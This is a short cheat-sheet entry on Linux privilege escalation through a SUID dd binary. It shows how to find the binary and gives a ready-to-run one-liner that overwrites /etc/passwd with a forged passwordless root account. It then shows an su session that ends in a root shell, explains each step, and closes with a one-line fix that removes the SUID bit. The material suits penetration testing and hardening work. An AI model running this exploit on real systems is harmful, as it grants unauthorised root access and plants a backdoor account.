# SUID PrivEsc: dd

# 1. Discovery
**Command used to find the SUID bit:**
```bash
find / -perm -4000 2>/dev/null | grep dd
```

Expected output:

```text
/bin/dd
```

# 2. Exploitation
the exploit/abuse command:

```bash
cp /etc/passwd /tmp/passwd && echo 'newroot::0:0:root:/root:/bin/bash' >> /tmp/passwd && dd if=/tmp/passwd of=/etc/passwd && su newroot
```

command output:

NO ROOT SHELL YET! DD WRITES THE FILE, SU GIVES YOU THE SHELL:

```bash
normalwww-datashell:/$ cp /etc/passwd /tmp/passwd && echo 'newroot::0:0:root:/root:/bin/bash' >> /tmp/passwd && dd if=/tmp/passwd of=/etc/passwd      <-- overwrite passwd via SUID dd

newroot::0:0:root:/root:/bin/bash

normalwww-datashell:/$ su newroot      <-- switch to new root user (no password)

rootshell# whoami             <-- shell change

root

rootshell#
```

# 3. Why it works
Breaking down the command chain: cp ... && echo ... && dd if=... of=/etc/passwd → su newroot

+ dd -> Because the binary has the SUID bit set, dd runs with root privileges (EUID=0). Normally /etc/passwd is owned by root and only root can write to it.

+ if=/tmp/passwd -> Input file is a copy of the original /etc/passwd plus the forged line. Unlike tee -a, dd overwrites the output file, so you first reconstruct the full file in /tmp.

+ of=/etc/passwd -> Output file is the real /etc/passwd. Since dd is SUID root, it can open and overwrite the root-owned file.

+ newroot::0:0:root:/root:/bin/bash -> A passwd entry with UID=0, GID=0, home /root, shell /bin/bash. The empty password field (::) means no password hash — su will not prompt for one.

+ su newroot -> Switches to the forged user. Because the password field is empty, no authentication is required, and the new session runs with UID=0 → root shell.

# 4. Mitigation (How to fix it)
Remove the SUID bit:

```bash
chmod u-s /bin/dd
```
